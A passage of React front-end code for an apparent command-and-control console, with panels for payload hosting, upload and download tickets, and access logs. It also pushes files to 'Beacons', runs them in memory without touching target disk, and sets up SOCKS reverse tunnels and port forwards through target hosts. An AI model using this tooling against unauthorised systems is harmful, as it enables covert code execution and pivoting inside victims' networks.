          <label className="checkbox-line"><input type="checkbox" checked={!!settings.payload_download_ip_restricted} onChange={e => setSettings({ ...settings, payload_download_ip_restricted: e.target.checked })} /> 载荷下载也受 IP 白名单限制（勾选后 /p 也检查，白名单为空时全部拒绝）</label>
          <button className="primary" onClick={saveSettings} disabled={busy}>保存设置</button>
        </div>
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="数据面监听服务" eyebrow="GLOBAL DATA PLANE / PAYLOAD + FILE TRANSFER">
      <div className="data-plane-panel">
        <div className="data-plane-status-row"><span className={`status ${dataPlane.status === 'listening' ? 'succeeded' : dataPlane.status === 'error' ? 'failed' : 'waiting'}`}>{String(dataPlane.status || 'stopped').toUpperCase()}</span><span className="micro">监听地址：{dataPlane.status === 'listening' ? `${dataPlane.host}:${dataPlane.port}` : '—'}</span><span className="micro">对外地址：{dataPlane.status === 'listening' ? dataPlane.public_url : '—'}</span></div>
        <div className="data-plane-form">
          <label>监听网卡<input value={dataPlaneForm.host} onChange={e => setDataPlaneForm({ ...dataPlaneForm, host: e.target.value })} placeholder="0.0.0.0 或 127.0.0.1" /></label>
          <label>监听端口<input type="number" min="1" max="65535" value={dataPlaneForm.port} onChange={e => setDataPlaneForm({ ...dataPlaneForm, port: e.target.value })} /></label>
          <label>对外访问主机<input value={dataPlaneForm.public_host} onChange={e => setDataPlaneForm({ ...dataPlaneForm, public_host: e.target.value })} placeholder="目标/浏览器可访问的 IP 或域名" /></label>
          <label className="checkbox-line"><input type="checkbox" checked={Boolean(dataPlaneForm.tls_enabled)} onChange={e => setDataPlaneForm({ ...dataPlaneForm, tls_enabled: e.target.checked })} /> 启用 HTTPS（使用 config/ca.crt + server.crt）</label>
        </div>
        <div className="data-plane-actions"><button className="primary" onClick={() => applyDataPlane(true)} disabled={busy}>保存并开启</button><button className="ghost danger" onClick={() => applyDataPlane(false)} disabled={busy || dataPlane.status !== 'listening'}>停止监听</button><span className="hint">/p 载荷下载、/u 上传、/d 下载共用这个端口；关闭后三者全部不可用，载荷生成也会被拒绝。</span></div>
        {dataPlane.error && <div className="banner error">{dataPlane.error}</div>}
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="访问日志" eyebrow="61325 ACCESS MONITOR" className="access-log-panel" right={<div className="quick-buttons access-log-actions"><span className="access-count-pill">{accessLogs.length} 条</span><button className="ghost" onClick={loadAccessLogs}>刷新日志</button><button className="ghost danger" onClick={clearAccessLogs} disabled={!accessLogs.length}>一键清除</button></div>}>
      <div className="access-log-hero">
        <div className="access-log-hero-copy"><strong>数据面访问监控</strong><span>记录 61325 的 /p 载荷下载、/u 上传、/d 文件下载以及任意 GET / POST / PUT 请求；未命中请求保持 401 / 0 字节。</span></div>
        <div className="access-log-stats">
          <div><span>总请求</span><strong>{accessStats.total}</strong></div>
          <div className="ok"><span>命中</span><strong>{accessStats.hits}</strong></div>
          <div className="bad"><span>401 / 未命中</span><strong>{accessStats.misses}</strong></div>
          <div className="cyan"><span>载荷下载</span><strong>{accessStats.payloads}</strong></div>
          <div className="violet"><span>文件传输</span><strong>{accessStats.transfers}</strong></div>
        </div>
      </div>
      <div className="access-toolbar">
        <input value={accessSearch} onChange={e => setAccessSearch(e.target.value)} placeholder="搜索 URL / IP / payload / artifact / reason / 请求体…" />
        <div className="access-filter-group">
          {[['all', '全部方法'], ['GET', 'GET'], ['POST', 'POST'], ['PUT', 'PUT'], ['OTHER', '其他']].map(([value, label]) => <button key={value} className={`access-filter-chip ${accessMethodFilter === value ? 'active' : ''}`} onClick={() => setAccessMethodFilter(value)}>{label}</button>)}
        </div>
        <div className="access-filter-group">
          {[['all', '全部结果'], ['hit', '命中'], ['miss', '未命中'], ['payload', '载荷下载'], ['transfer', '文件传输']].map(([value, label]) => <button key={value} className={`access-filter-chip ${accessResultFilter === value ? 'active' : ''}`} onClick={() => setAccessResultFilter(value)}>{label}</button>)}
        </div>
        {accessFilterActive && <button className="ghost access-filter-reset" onClick={() => { setAccessSearch(''); setAccessMethodFilter('all'); setAccessResultFilter('all') }}>重置筛选</button>}
      </div>
      <div className="access-log-list">
        {pagedAccessLogs.map((item, index) => {
          const method = String(item.method || '').toUpperCase()
          const hasBody = ['POST', 'PUT', 'PATCH'].includes(method)
          const miss = accessIsMiss(item)
          const target = item.payload_id
            ? `payload=${item.payload_id}${item.payload_name ? ` · ${item.payload_name}` : ''}${item.beacon_id ? ` · beacon=${item.beacon_id}` : ''}`
            : item.artifact_id
              ? `artifact=${item.artifact_id}${item.filename ? ` · ${item.filename}` : ''}${item.folder ? ` · /${item.folder}/` : ''}`
              : item.folder && item.filename ? `/${item.folder}/${item.filename}` : ''
          return <article className={`access-log-card ${miss ? 'is-miss' : 'is-hit'}`} key={item.id || `${item.timestamp || ''}-${index}`}>
            <span className="access-log-rail" />
            <div className="access-log-content">
              <div className="access-log-head">
                <span className={`mono access-method method-${method.toLowerCase()}`}>{method || '—'}</span>
                <span className={`access-code ${miss ? 'bad' : 'ok'}`}>{item.status ?? '—'}</span>
                <span className={`access-kind-badge ${accessKindClass(item)}`}>{accessKindLabel(item)}</span>
                <span className="mono access-log-ip">{item.client_ip || '—'}</span>
                <span className="mono access-log-time">{String(item.timestamp || '').replace('T', ' ').slice(0, 19)}</span>
                <span className="mono access-log-metrics">{Number(item.response_bytes || 0)} B · {Number(item.duration_ms || 0).toFixed(1)} ms</span>
              </div>
              <div className="access-log-url mono" title={item.url || item.path}>{item.url || item.path || '/'}</div>
              {(target || item.reason) && <div className="access-log-chips">{target && <span className="access-chip target">{target}</span>}{item.reason && <span className="access-chip reason">{item.reason}</span>}</div>}
              {hasBody && <div className="access-log-body"><div className="access-body-label">请求体{item.body_encoding === 'base64' ? ' · BASE64' : ''}</div><pre>{item.body_preview ? item.body_preview : '（空）'}{item.body_truncated ? ' …（已截断，仅显示前 4KB）' : ''}</pre></div>}
              {(item.user_agent || item.referer) && <div className="access-log-meta mono">{item.user_agent ? `UA: ${item.user_agent}` : ''}{item.user_agent && item.referer ? ' · ' : ''}{item.referer ? `Referer: ${item.referer}` : ''}</div>}
            </div>
          </article>
        })}
        {!filteredAccessLogs.length && <div className="access-log-empty"><strong>{accessLogs.length ? '没有符合当前筛选条件的访问记录' : '还没有访问记录'}</strong><span>{accessLogs.length ? '调整搜索词或筛选条件后再试。' : '目标访问 61325 的 /p、/u、/d 或任意 GET / POST 路径后会显示在这里。'}</span></div>}
      </div>
      <ListPagination
        currentPage={accessCurrentPage}
        pageCount={accessPageCount}
        pageSize={accessPageSize}
        onPageSizeChange={setAccessPageSize}
        pageInput={accessPageInput}
        onPageInputChange={setAccessPageInput}
        onJump={jumpAccessPage}
        onPageChange={setAccessPage}
        summary={<>第 <strong>{accessCurrentPage}</strong> / {accessPageCount} 页 · 筛选后 {filteredAccessLogs.length} 条 · 本页 {pagedAccessLogs.length} 条</>}
      />
    </Panel>
    {importOpen && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">BATCH IMPORT</div><h2>批量导入 IP 白名单</h2><p className="micro">每行一个 CIDR / IP，也支持逗号分隔。</p></div><button className="ghost" onClick={() => setImportOpen(false)}>关闭</button></div><div className="form"><textarea className="import-ip-textarea" value={importText} onChange={e => setImportText(e.target.value)} placeholder="192.0.2.0/24&#10;10.0.0.5/32" autoFocus /><div className="modal-actions"><button className="ghost" onClick={() => setImportOpen(false)}>取消</button><button className="primary" onClick={importIps}>导入</button></div></div></div></div>}
    {ticketModal && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">RANDOM TRANSFER TICKET</div><h2>{ticketModal.mode === 'edit' ? '编辑 Ticket' : '新增 Ticket'}</h2><p className="micro">每个 Ticket 独立设置来源 IP 白名单、有效期和最大大小。</p></div><button className="ghost" onClick={() => setTicketModal(null)}>关闭</button></div><div className="form"><label>传输方向<select value={ticketForm.direction} disabled={ticketModal.mode === 'edit'} onChange={e => setTicketForm({ ...ticketForm, direction: e.target.value })}><option value="upload">上传（目标 → 服务端）</option><option value="download">下载（服务端 → 目标 / 浏览器）</option></select></label>{ticketForm.direction === 'download' ? <div className="hint">下载 Ticket 不绑定文件。创建后把服务端文件中的 /随机文件夹/原文件名.file 追加到下载 URL 后面即可形成完整 curl 下载命令。</div> : <div className="hint">上传 Ticket 只需要 URL：/u/&lt;ticket&gt;/。上传时服务端自动生成随机文件夹和原文件名 + .file。</div>}<div className="file-security-section"><div className="file-security-head"><div><strong>允许来源 IP 白名单</strong><small>这个 Ticket 独立校验，不会自动继承其他 Ticket 的修改</small></div></div><div className="ip-pill-list">{ticketForm.allowed_ips.length ? ticketForm.allowed_ips.map(value => <span className="ip-pill" key={value}><code>{value}</code><button onClick={() => removeTicketIp(value)}>×</button></span>) : <span className="empty">尚未添加允许 IP；未设置时 Ticket 无法通过 IP 校验。</span>}</div><div className="ip-add-row"><input value={ticketIpDraft} onChange={e => setTicketIpDraft(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); addTicketIp() } }} placeholder="CIDR / IP" /><button className="primary" onClick={addTicketIp}>添加 IP</button><button className="ghost" onClick={() => setTicketImportOpen(prev => !prev)}>批量导入</button></div>{ticketImportOpen && <div className="ticket-import-box"><textarea className="import-ip-textarea" value={ticketImportText} onChange={e => setTicketImportText(e.target.value)} placeholder="每行一个 CIDR / IP，也支持逗号分隔&#10;192.0.2.0/24&#10;10.0.0.5/32" autoFocus /><button className="primary" onClick={importTicketIps}>导入到当前 Ticket</button></div>}</div><div className="ticket-limit-block"><label>最大文件大小(bytes)<input type="number" min="1" value={ticketForm.max_bytes} onChange={e => setTicketForm({ ...ticketForm, max_bytes: e.target.value })} /></label><div className="ticket-limit-row"><label>失效次数（一次上传/下载算一次）<input type="number" min="1" value={ticketForm.max_uses} disabled={ticketForm.unlimited_uses} onChange={e => setTicketForm({ ...ticketForm, max_uses: e.target.value })} /></label><label>有效期(秒)<input type="number" min="30" value={ticketForm.ttl_seconds} disabled={ticketForm.unlimited_ttl} onChange={e => setTicketForm({ ...ticketForm, ttl_seconds: e.target.value })} /></label><label className="checkbox-line"><input type="checkbox" checked={ticketForm.unlimited_uses} onChange={e => setTicketForm({ ...ticketForm, unlimited_uses: e.target.checked })} /> 无限次数</label><label className="checkbox-line"><input type="checkbox" checked={ticketForm.unlimited_ttl} onChange={e => setTicketForm({ ...ticketForm, unlimited_ttl: e.target.checked })} /> 无限有效期</label></div></div><div className="modal-actions"><button className="ghost" onClick={() => setTicketModal(null)}>取消</button><button className="primary" onClick={saveTicket} disabled={busy}>{ticketModal.mode === 'edit' ? '保存 Ticket' : '创建 Ticket'}</button></div></div></div></div>}
    {memexecArtifact && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">IN-MEMORY EXECUTION</div><h2>内存执行服务端程序</h2><p className="micro">{memexecArtifact.name} · 由 Beacon 下载到内存后直接执行，不写目标磁盘</p></div><button className="ghost" onClick={() => setMemexecArtifact(null)}>关闭</button></div><div className="form"><label>目标 Beacon<select value={memexecBeacon} onChange={e => setMemexecBeacon(e.target.value)}>{onlineBeacons.map(item => <option value={item.id} key={item.id}>{item.hostname} · {item.remote_ip || item.client_ip || '—'} · {item.protocol} · Beacon ID: {item.id}</option>)}</select></label>{memexecBeacon && <div className="hint">对应 Beacon ID：<code>{memexecBeacon}</code></div>}<label>执行超时(秒，0=不限制)<input type="number" min="0" max="86400" value={memexecTimeout} onChange={e => setMemexecTimeout(e.target.value)} /></label><label>程序参数（可选）<input value={memexecArgs} onChange={e => setMemexecArgs(e.target.value)} placeholder='--foo bar "hello world"' /></label><label className="checkbox-line"><input type="checkbox" checked={memexecCompress} onChange={e => setMemexecCompress(e.target.checked)} /> 中间使用 zlib 压缩传输，载荷在内存中解压后执行</label>{!onlineBeacons.length && <div className="empty">当前没有在线 Beacon</div>}<div className="modal-actions"><button className="ghost" onClick={() => setMemexecArtifact(null)}>取消</button><button className="primary" onClick={memexecToBeacon} disabled={memexecBusy || !onlineBeacons.length}>{memexecBusy ? '下发中…' : '下发并内存执行'}</button></div></div></div></div>}
    {pushArtifact && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">PUSH ARTIFACT</div><h2>下发到 Beacon</h2><p className="micro">{pushArtifact.name} · {fmtBytes(pushArtifact.size)}</p></div><button className="ghost" onClick={() => setPushArtifact(null)}>关闭</button></div><div className="form"><label>目标 Beacon<select value={pushBeacon} onChange={e => setPushBeacon(e.target.value)}>{onlineBeacons.map(item => <option value={item.id} key={item.id}>{item.hostname} · {item.remote_ip || item.client_ip || '—'} · {item.protocol} · Beacon ID: {item.id}</option>)}</select></label>{pushBeacon && <div className="hint">对应 Beacon ID：<code>{pushBeacon}</code></div>}<label>目标路径<input value={pushPath} onChange={e => setPushPath(e.target.value)} /></label>{!onlineBeacons.length && <div className="empty">当前没有在线 Beacon</div>}<div className="modal-actions"><button className="ghost" onClick={() => setPushArtifact(null)}>取消</button><button className="primary" onClick={pushToBeacon} disabled={busy || !onlineBeacons.length}>下发文件</button></div></div></div></div>}
  </div>{confirmModal}</>
}


function proxyFormFrom(data) {
  const socks = data?.socks || {}
  const tunnel = data?.tunnel || {}
  const routing = data?.routing || {}
  const limits = data?.limits || {}
  return {
    enabled: Boolean(data?.enabled),
    socks_host: socks.host || '0.0.0.0',
    socks_port: socks.port || 1080,
    socks_public_host: socks.public_host || '',
    socks_allowlist: (socks.allowlist || ['*']).join('\n'),
    socks_auth_required: socks.auth_required !== false,
    socks_username: socks.username || 'socks',
    socks_password: socks.password || '',
    socks_max_connections: socks.max_connections || 256,
    socks_idle_timeout_seconds: socks.idle_timeout_seconds || 0,
    tunnel_host: tunnel.host || '0.0.0.0',
    tunnel_port: tunnel.port || 1081,
    tunnel_public_host: tunnel.public_host || '',
    tunnel_tls_enabled: Boolean(tunnel.tls_enabled),
    tunnel_allowlist: (tunnel.allowlist || ['*']).join('\n'),
    pool_size_per_beacon: tunnel.pool_size_per_beacon || 2,
    max_tunnels_per_beacon: tunnel.max_tunnels_per_beacon || 8,
    max_streams_per_tunnel: tunnel.max_streams_per_tunnel || 512,
    heartbeat_seconds: tunnel.heartbeat_seconds || 10,
    handshake_timeout_seconds: tunnel.handshake_timeout_seconds || 5,
    tunnel_idle_timeout_seconds: tunnel.idle_timeout_seconds || 60,
    routing_mode: routing.mode || 'auto',
    default_beacon_id: routing.default_beacon_id || '',
    stream_window_bytes: limits.stream_window_bytes || 2097152,
    connection_window_bytes: limits.connection_window_bytes || 8388608,
    connect_timeout_seconds: limits.connect_timeout_seconds || 10,
  }
}

function proxyConfigFromForm(form) {
  const splitAllowlist = (value) => String(value || '').split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
  return {
    enabled: Boolean(form.enabled),
    socks: {
      host: String(form.socks_host || '').trim(),
      port: Number(form.socks_port || 1080),
      public_host: String(form.socks_public_host || '').trim(),
      allowlist: splitAllowlist(form.socks_allowlist),
      auth_required: Boolean(form.socks_auth_required),
      username: String(form.socks_username || '').trim(),
      password: String(form.socks_password || ''),
      max_connections: Number(form.socks_max_connections || 256),
      idle_timeout_seconds: Number(form.socks_idle_timeout_seconds || 0),
    },
    tunnel: {
      host: String(form.tunnel_host || '').trim(),
      port: Number(form.tunnel_port || 1081),
      public_host: String(form.tunnel_public_host || '').trim(),
      tls_enabled: Boolean(form.tunnel_tls_enabled),
      allowlist: splitAllowlist(form.tunnel_allowlist),
      pool_size_per_beacon: Number(form.pool_size_per_beacon || 2),
      max_tunnels_per_beacon: Number(form.max_tunnels_per_beacon || 8),
      max_streams_per_tunnel: Number(form.max_streams_per_tunnel || 512),
      heartbeat_seconds: Number(form.heartbeat_seconds || 10),
      handshake_timeout_seconds: Number(form.handshake_timeout_seconds || 5),
      idle_timeout_seconds: Number(form.tunnel_idle_timeout_seconds || 60),
    },
    routing: {
      mode: form.routing_mode || 'auto',
      default_beacon_id: String(form.default_beacon_id || '').trim(),
    },
    limits: {
      stream_window_bytes: Number(form.stream_window_bytes || 2097152),
      connection_window_bytes: Number(form.connection_window_bytes || 8388608),
      connect_timeout_seconds: Number(form.connect_timeout_seconds || 10),
    },
  }
}

function ProxyManagerPage() {
  const paneActive = usePaneActive()
  const [state, setState] = useState(null)
  const [form, setForm] = useState(null)
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const [showPass, setShowPass] = useState(false)
  const [examplesOpen, setExamplesOpen] = useState(false)
  const [configDirty, setConfigDirty] = useState(false)
  const [groups, setGroups] = useState([])
  const [groupFilter, setGroupFilter] = useState('all')
  const [showStashed, setShowStashed] = useState(false)
  const [eventPage, setEventPage] = useState(1)
  const [eventPageSize, setEventPageSize] = useState(DEFAULT_LIST_PAGE_SIZE)
  const [eventPageInput, setEventPageInput] = useState('1')
  const [tunnelStatus, setTunnelStatus] = useState(null)
  const [modeBeaconId, setModeBeaconId] = useState('')
  const [modeTab, setModeTab] = useState('tunnel')
  const [modeMsg, setModeMsg] = useState('')
  const [modeTone, setModeTone] = useState('info')
  const [modeBusy, setModeBusy] = useState(false)
  const [portForwards, setPortForwards] = useState([])
  const [socksServers, setSocksServers] = useState([])
  const [portForwardsLoaded, setPortForwardsLoaded] = useState(false)
  const [socksServersLoaded, setSocksServersLoaded] = useState(false)
  const [pfForm, setPfForm] = useState({ listen_host: '0.0.0.0', port: '', target: '', max_connections: '256' })
  const [socksdForm, setSocksdForm] = useState({ listen_host: '0.0.0.0', port: '1080', username: '', password: '', max_connections: '256' })
  const dirtyRef = useRef(false)

  const loadGroups = useCallback(async () => {
    try {
      const data = await action('group.list')
      setGroups(Array.isArray(data) ? data : [])
    } catch { /* group filtering is optional */ }
  }, [])
  useEffect(() => { void loadGroups() }, [loadGroups])
  const load = useCallback(async () => {
    if (!isDocumentVisible()) return
    try {
      const data = await action('proxy.get', showStashed ? { include_stashed: true } : {})
      setState(data)
      if (!dirtyRef.current) setForm(proxyFormFrom(data))
    } catch (err) { setMsg(err.message) }
  }, [showStashed])
  useActivePolling(load, 1000, paneActive)
  const edit = (patch) => {
    dirtyRef.current = true
    setConfigDirty(true)
    setForm(prev => ({ ...(prev || {}), ...patch }))
  }
  const saveConfig = async (start = false) => {
    if (!form) return
    setBusy(true); setMsg('')
    try {
      const config = proxyConfigFromForm(form)
      if (start) {
        config.enabled = true
        edit({ enabled: true })
      }
      const data = await action('proxy.config.set', { config, apply: Boolean(start) })
      setState(data)
      dirtyRef.current = false
      setConfigDirty(false)
      setForm(proxyFormFrom(data))
      setMsg(start ? `代理已保存并启动：${data?.socks?.public_url || ''} / ${data?.tunnel?.public_url || ''}` : '代理配置已保存')
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const stopProxy = async () => {
    setBusy(true); setMsg('')
    try {
      const data = await action('proxy.stop', {})
      setState(data)
      dirtyRef.current = false
      setConfigDirty(false)
      setForm(proxyFormFrom(data))
      setMsg('代理监听已停止，所有 SOCKS 连接与反向隧道已关闭')
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const resetPassword = async () => {
    setBusy(true); setMsg('')
    try {
      const data = await action('proxy.password.reset', {})
      setState(data)
      const nextForm = proxyFormFrom(data)
      setForm(nextForm)
      setShowPass(true)
      dirtyRef.current = false
      setConfigDirty(false)
      setMsg(`代理密码已重置：${nextForm.socks_password}`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const selectRouting = async (mode, beaconId = '') => {
    setBusy(true); setMsg('')
    try {
      const data = await action('proxy.beacon.select', { mode, beacon_id: beaconId })
      setState(data)
      const nextRouting = data?.routing || { mode, default_beacon_id: beaconId }
      setForm(prev => prev ? {
        ...prev,
        routing_mode: nextRouting.mode || (mode === 'fixed' ? 'fixed' : 'auto'),
        default_beacon_id: nextRouting.default_beacon_id || '',
      } : proxyFormFrom(data))
      setMsg(mode === 'fixed' ? `默认目标 Beacon 已设置为 ${beaconId}` : '目标路由已切换为自动选择')
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const setStash = async (target, stashed) => {
    setBusy(true); setMsg('')
    try {
      let defaultSwitched = false
      if (stashed && form?.routing_mode === 'fixed' && form?.default_beacon_id === target.id) {
        const routed = await action('proxy.beacon.select', { mode: 'auto', beacon_id: '' })
        setState(routed)
        setForm(prev => prev ? { ...prev, routing_mode: 'auto', default_beacon_id: '' } : proxyFormFrom(routed))
        defaultSwitched = true
      }
      await action('beacon.stash', { beacon_id: target.id, stashed })
      const label = target.hostname || target.id
      setMsg(stashed ? `已收纳 ${label}${defaultSwitched ? '，默认路由已切回自动' : ''}` : `已恢复 ${label}`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const clearProxyEvents = async () => {
    setBusy(true); setMsg('')
    try {
      const result = await action('proxy.logs.clear', {})
      setMsg(`已清空 ${result?.cleared ?? 0} 条代理事件`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const closeConnection = async (connectionId) => {
    try {
      await action('proxy.connection.close', { connection_id: connectionId })
      setMsg(`已请求关闭连接 ${connectionId}`)
      await load()
    } catch (err) { setMsg(err.message) }
  }
  const closeConnectionsFor = async (beaconId = '') => {
    try {
      const result = await action('proxy.connection.close_all', { beacon_id: beaconId })
      setMsg(`已请求关闭 ${result?.closed || 0} 条连接`)
      await load()
    } catch (err) { setMsg(err.message) }
  }
  const startBeaconTunnel = async (beaconId) => {
    const targetBeacon = (state?.beacons || []).find(item => item.id === beaconId)
    const hostname = targetBeacon?.hostname || beaconId
    setBusy(true); setMsg(''); setTunnelStatus(null)
    try {
      const result = await action('proxy.beacon.start', { beacon_id: beaconId })
      const taskId = result?.task?.id || result?.task_id || ''
      const poolSize = Math.max(1, Number(result?.pool_size || 1))
      setTunnelStatus({
        beaconId,
        hostname,
        taskId,
        poolSize,
        startedAt: Date.now(),
        phase: 'waiting',
        tone: 'info',
        message: result?.reused
          ? `已复用 ${hostname} 的 SOCKS 反向隧道${taskId ? ' · 任务 ' + taskId : ''}，正在确认连接状态…`
          : `正在启动 ${hostname} 的 SOCKS 反向隧道${taskId ? ' · 任务 ' + taskId : ''}，等待隧道回连…`,
      })
      await load()
    } catch (err) {
      setTunnelStatus({ beaconId, hostname, phase: 'error', tone: 'error', message: `隧道启动失败：${err.message}` })
    } finally { setBusy(false) }
  }
  const stopBeaconTunnel = async (beaconId) => {
    try {
      setTunnelStatus(null)
      await action('proxy.beacon.stop', { beacon_id: beaconId })
      setMsg(`已停止 ${beaconId} 的 SOCKS 反向隧道`)
      await load()
    } catch (err) { setMsg(err.message) }
  }
  const openModeConfig = (item) => {
    setModeBeaconId(item.id)
    setModeTab('tunnel')
    setModeMsg('')
    setModeTone('info')
    setModeBusy(false)
    setPortForwards([])
    setSocksServers([])
    setPortForwardsLoaded(false)
    setSocksServersLoaded(false)
  }
  const closeModeConfig = () => {
    if (modeBusy) return
    setModeBeaconId('')
    setModeMsg('')
  }
  const runModePluginTask = async (plugin, taskArgs, label) => {
    if (!modeBeaconId) throw new Error('未选择 Beacon')
    const target = (state?.beacons || []).find(item => item.id === modeBeaconId)
    if (!target) throw new Error('Beacon 不存在或已被收纳')
    if (!target.online) throw new Error('Beacon 不在线，无法执行目标侧服务配置')
    setModeTone('info')
    setModeMsg(`${label}：正在创建任务…`)
    const task = await action('task.create', { beacon_id: modeBeaconId, plugin, args: taskArgs })
    setModeMsg(`${label}：任务已创建 ${task?.id || ''}，等待 Beacon 执行…`)
    const done = await waitTask(task.id, current => {
      if (current?.status) setModeMsg(`${label}：任务状态 ${current.status}${current.error ? ' · ' + current.error : ''}`)
    }, { timeoutMs: 60000 })
    if (done?.timedOut) throw new Error(`${label}等待超时：Beacon 未在 60 秒内返回结果`)
    if (done?.status !== 'succeeded') throw new Error(done?.error || done?.output || `${label}失败：${done?.status || 'unknown'}`)
    const data = normalizeTaskData(done)
    if (data && data.ok === false) throw new Error(data.error || `${label}失败`)
    return data || {}
  }
  const refreshPortForwardList = async () => {
    const data = await runModePluginTask('portfwd', { op: 'list' }, '端口转发列表')
    const list = Array.isArray(data.forwards) ? data.forwards : []
    setPortForwards(list)
    setPortForwardsLoaded(true)
    return list
  }
  const refreshSocksServerList = async () => {
    const data = await runModePluginTask('socksd', { op: 'list' }, '目标 SOCKS 代理列表')
    const list = Array.isArray(data.servers) ? data.servers : []
    setSocksServers(list)
    setSocksServersLoaded(true)
    return list
  }
  const openModeTab = (nextTab) => {
    if (modeBusy) return
    // Switching tabs is a pure UI action. Target-side plugins are queried
    // only when the operator explicitly clicks 查看状态 / 刷新状态 / 启动.
    setModeTab(nextTab)
    setModeMsg('')
    setModeTone('info')
  }
  const queryPortForwardStatus = async () => {
    if (modeBusy) return
    setModeBusy(true)
    try {
      const list = await refreshPortForwardList()
      setModeTone('success')
      setModeMsg(`端口转发状态已刷新，共 ${list.length} 条`)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const querySocksServerStatus = async () => {
    if (modeBusy) return
    setModeBusy(true)
    try {
      const list = await refreshSocksServerList()
      setModeTone('success')
      setModeMsg(`目标 SOCKS5 代理状态已刷新，共 ${list.length} 个`)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const startPortForward = async () => {
    if (modeBusy) return
    const port = Number(pfForm.port)
    if (!Number.isInteger(port) || port < 1 || port > 65535) { setModeTone('error'); setModeMsg('监听端口必须是 1-65535 的整数'); return }
    if (!pfForm.target.trim()) { setModeTone('error'); setModeMsg('请填写转发目标，例如 127.0.0.1:3389 或 http://127.0.0.1:8080'); return }
    setModeBusy(true)
    try {
      const data = await runModePluginTask('portfwd', {
        op: 'start',
        listen_host: pfForm.listen_host.trim() || '0.0.0.0',
        port,
        target: pfForm.target.trim(),
        max_connections: Number(pfForm.max_connections || 256),
      }, '启动端口转发')
      const successMsg = `端口转发已启动：${data.listen_host || pfForm.listen_host}:${data.listen_port || port} → ${data.target || pfForm.target} · ID ${data.forward_id || '—'}`
      const list = await refreshPortForwardList()
      setPortForwards(list)
      setModeTone('success')
      setModeMsg(successMsg)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const stopPortForward = async (forwardId) => {
    if (modeBusy) return
    setModeBusy(true)
    try {
      const data = await runModePluginTask('portfwd', { op: 'stop', forward_id: forwardId }, '停止端口转发')
      const successMsg = `端口转发已停止：${data.forward_id || forwardId}`
      const list = await refreshPortForwardList()
      setPortForwards(list)
      setModeTone('success')
      setModeMsg(successMsg)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const startTargetSocks = async () => {
    if (modeBusy) return
    const port = Number(socksdForm.port)
    if (!Number.isInteger(port) || port < 1 || port > 65535) { setModeTone('error'); setModeMsg('监听端口必须是 1-65535 的整数'); return }
    const username = socksdForm.username.trim()
    const password = socksdForm.password
    if ((username && !password) || (!username && password)) { setModeTone('error'); setModeMsg('用户名和密码需同时填写，或都留空表示无认证'); return }
    setModeBusy(true)
    try {
      const data = await runModePluginTask('socksd', {
        op: 'start',
        listen_host: socksdForm.listen_host.trim() || '0.0.0.0',
        port,
        username,
        password,
        max_connections: Number(socksdForm.max_connections || 256),
      }, '启动目标 SOCKS5 代理')
      const successMsg = `目标 SOCKS5 代理已启动：${data.listen_host || socksdForm.listen_host}:${data.listen_port || port} · ${data.auth_required ? '用户名密码认证' : '无认证'} · ID ${data.server_id || '—'}`
      const list = await refreshSocksServerList()
      setSocksServers(list)
      setModeTone('success')
      setModeMsg(successMsg)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const stopTargetSocks = async (serverId) => {
    if (modeBusy) return
    setModeBusy(true)
    try {
      const data = await runModePluginTask('socksd', { op: 'stop', server_id: serverId }, '停止目标 SOCKS5 代理')
      const successMsg = `目标 SOCKS5 代理已停止：${data.server_id || serverId}`
      const list = await refreshSocksServerList()
      setSocksServers(list)
      setModeTone('success')
      setModeMsg(successMsg)
    } catch (err) { setModeTone('error'); setModeMsg(err.message) } finally { setModeBusy(false) }
  }
  const metrics = state?.metrics || {}
  const connections = state?.connections || []
  const activeGroup = groups.find(item => item.id === groupFilter)
  const groupMemberIds = new Set(activeGroup?.beacon_ids || [])
  const allProxyBeacons = state?.beacons || []
  const viewBeacons = showStashed
    ? allProxyBeacons.filter(item => item.stashed)
    : allProxyBeacons.filter(item => !item.stashed)
  const proxyBeacons = viewBeacons.filter(item => groupFilter === 'all' || groupMemberIds.has(item.id))
  const modeBeaconLive = modeBeaconId ? ((state?.beacons || []).find(item => item.id === modeBeaconId) || null) : null
  const events = state?.events || []
  const orderedEvents = events.slice().reverse()
  const eventPageCount = Math.max(1, Math.ceil(orderedEvents.length / eventPageSize))
  const eventCurrentPage = Math.min(Math.max(1, eventPage), eventPageCount)
  const pagedEvents = orderedEvents.slice((eventCurrentPage - 1) * eventPageSize, eventCurrentPage * eventPageSize)
  const jumpEventPage = (value) => {
    const parsed = Math.floor(Number(value))
    if (!Number.isFinite(parsed)) return
    setEventPage(Math.min(Math.max(1, parsed), eventPageCount))
  }
  useEffect(() => { setEventPage(1) }, [eventPageSize])
  useEffect(() => { if (eventPage !== eventCurrentPage) setEventPage(eventCurrentPage) }, [eventPage, eventCurrentPage])
  useEffect(() => { setEventPageInput(String(eventCurrentPage)) }, [eventCurrentPage])
  useEffect(() => {
    if (!tunnelStatus || tunnelStatus.phase === 'connected') return
    const target = (state?.beacons || []).find(item => item.id === tunnelStatus.beaconId)
    if (!target) return
    const hostname = target.hostname || tunnelStatus.hostname || target.id
    const poolSize = Math.max(1, Number(tunnelStatus.poolSize || 1))
